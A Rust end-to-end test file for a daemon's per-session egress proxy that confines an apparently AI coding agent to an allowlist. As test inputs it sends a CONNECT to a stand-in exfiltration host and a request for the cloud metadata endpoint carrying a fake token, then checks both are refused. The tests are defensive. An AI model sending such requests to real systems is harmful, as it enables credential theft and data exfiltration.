#![cfg(unix)] // daemon end-to-end tests use unix sockets and a POSIX fake CLI
#![allow(clippy::result_large_err, clippy::unwrap_used, clippy::expect_used)] // test helpers outside #[test] fns
//! PLQ-550: the per-session egress proxy end to end (daemon binary + fake claude). No external
//! network: every request here is refused before the proxy resolves or connects anything.

mod common;

use common::*;
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

fn finished(sid: &str) -> impl FnMut(&Value) -> bool + '_ {
    move |e| is(e, "agent.turn.finished", sid)
}

async fn ask(c: &mut hive5_core::client::Client, sid: &str, text: &str) -> String {
    c.call("session.send", json!({"sessionId": sid, "text": text})).await.unwrap();
    let fin = wait_event(c, T, finished(sid)).await;
    fin["data"]["result"].as_str().unwrap_or_default().to_string()
}

async fn roundtrip(addr: &str, req: &[u8]) -> String {
    let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
    s.write_all(req).await.unwrap();
    let mut out = Vec::new();
    let _ = tokio::time::timeout(T, s.read_to_end(&mut out)).await;
    String::from_utf8_lossy(&out).into_owned()
}

#[tokio::test]
async fn proxy_mode_sets_the_proxy_variables_and_reports_refusals() {
    let d = TestDaemon::start().await;
    let mut c = d.client().await;
    subscribe(&mut c, json!({"types": ["agent.turn.finished", "agent.event"]})).await;
    // a client-supplied proxy variable never wins over the session's egress proxy
    let r = c
        .call(
            "session.start",
            json!({"kind": "agent", "cwd": d.workspace, "env": {"HTTPS_PROXY": "http://elsewhere.test:3128"},
                "isolation": {"network": {"mode": "proxy", "allow": ["allowed.test"], "includeDefaults": false}},
                "agent": {"permissionMode": "full"}}),
        )
        .await
        .unwrap();
    let sid = r["session"]["id"].as_str().unwrap().to_string();
    let keys: Vec<&str> = r["session"]["isolation"]["envKeys"].as_array().unwrap().iter().map(|k| k.as_str().unwrap()).collect();
    for k in ["HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy", "NO_PROXY", "no_proxy"] {
        assert!(keys.contains(&k), "{k} missing: {keys:?}");
    }

    let https = ask(&mut c, &sid, "env:HTTPS_PROXY").await;
    let addr = https.strip_prefix("http://127.0.0.1:").map(|p| format!("127.0.0.1:{p}")).unwrap_or_else(|| panic!("HTTPS_PROXY = {https}"));
    assert_eq!(ask(&mut c, &sid, "env:ALL_PROXY").await, format!("socks5h://{addr}"));
    assert_eq!(ask(&mut c, &sid, "env:NO_PROXY").await, "localhost,127.0.0.1,::1");
    // the unix socket next to the session's other sockets
    assert!(std::fs::read_dir(d.state.join("sessions").join(&sid)).unwrap().flatten().any(|e| e.file_name() == "egress.sock"));

    let r = roundtrip(&addr, b"CONNECT exfil.example:443 HTTP/1.1\r\nHost: exfil.example:443\r\n\r\n").await;
    assert!(r.starts_with("HTTP/1.1 403 Forbidden"), "{r}");
    let r = roundtrip(&addr, b"GET http://169.254.169.254/latest/meta-data/?token=s3cr3t HTTP/1.1\r\nAuthorization: Bearer s3cr3t\r\n\r\n").await;
    assert!(r.starts_with("HTTP/1.1 403 Forbidden"), "{r}");

    let mut notices = Vec::new();
    while notices.len() < 2 {
        let e = wait_event(&mut c, T, |e| is(e, "agent.event", &sid) && e["data"]["event"]["type"] == "thinking").await;
        notices.push(e["data"]["event"]["text"].as_str().unwrap().to_string());
    }
    assert_eq!(notices[0], "Network: blocked a connection to exfil.example:443 (not on the network allowlist).");
    assert_eq!(notices[1], "Network: blocked a connection to 169.254.169.254:80 (not on the network allowlist).");
    assert!(notices.iter().all(|n| !n.contains("s3cr3t") && !n.contains("meta-data")), "no path, query or headers in events: {notices:?}");

    // the proxy stops with the session
    c.call("session.kill", json!({"sessionId": sid})).await.unwrap();
    let mut closed = false;
    for _ in 0..50 {
        if tokio::net::TcpStream::connect(&addr).await.is_err() {
            closed = true;
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert!(closed, "the proxy listener is gone after the session exited");
}

#[tokio::test]
async fn default_and_direct_sessions_get_no_proxy() {
    let d = TestDaemon::start().await;
    let mut c = d.client().await;
    subscribe(&mut c, json!({"types": ["agent.turn.finished"]})).await;
    for isolation in [json!({}), json!({"network": true}), json!({"network": {"mode": "direct"}})] {
        let r =
            c.call("session.start", json!({"kind": "agent", "cwd": d.workspace, "isolation": isolation, "agent": {"permissionMode": "full"}})).await.unwrap();
        let sid = r["session"]["id"].as_str().unwrap().to_string();
        assert!(!std::fs::read_dir(d.state.join("sessions").join(&sid)).unwrap().flatten().any(|e| e.file_name() == "egress.sock"));
        let all = ask(&mut c, &sid, "env:ALL_PROXY").await;
        assert!(!all.starts_with("socks5h://127.0.0.1:"), "{isolation}: ALL_PROXY = {all}");
    }
    // a bad allowlist is refused up front
    let e = rpc_err(
        c.call(
            "session.start",
            json!({"kind": "agent", "cwd": d.workspace, "isolation": {"network": {"mode": "proxy", "allow": ["*"]}}, "agent": {"permissionMode": "full"}}),
        )
        .await,
    );
    assert_eq!(e.code, -32602);
}

#[tokio::test]
async fn the_proxy_comes_back_after_a_daemon_restart() {
    let mut d = TestDaemon::start().await;
    let (sid, before) = {
        let mut c = d.client().await;
        subscribe(&mut c, json!({"types": ["agent.turn.finished"]})).await;
        let r = c
            .call(
                "session.start",
                json!({"kind": "agent", "cwd": d.workspace, "isolation": {"network": {"mode": "proxy"}}, "agent": {"permissionMode": "full"}}),
            )
            .await
            .unwrap();
        let sid = r["session"]["id"].as_str().unwrap().to_string();
        let before = ask(&mut c, &sid, "env:HTTPS_PROXY").await;
        c.call("server.stop", json!({"drain": true, "timeoutSec": 20})).await.unwrap();
        (sid, before)
    };
    assert_eq!(d.wait_exit(std::time::Duration::from_secs(20)).await, Some(0));
    d.spawn().await;
    let mut c = d.client().await;
    subscribe(&mut c, json!({"types": ["agent.turn.finished", "agent.event"]})).await;
    let after = ask(&mut c, &sid, "env:HTTPS_PROXY").await;
    assert!(after.starts_with("http://127.0.0.1:"), "{after}");
    let addr = after.trim_start_matches("http://").to_string();
    // the restarted proxy answers (and still refuses what is not allowed)
    let r = roundtrip(&addr, b"CONNECT exfil.example:443 HTTP/1.1\r\n\r\n").await;
    assert!(r.starts_with("HTTP/1.1 403"), "{before} -> {after}: {r}");
    let e = wait_event(&mut c, T, |e| is(e, "agent.event", &sid) && e["data"]["event"]["type"] == "thinking").await;
    assert!(e["data"]["event"]["text"].as_str().unwrap().contains("exfil.example:443"));
}
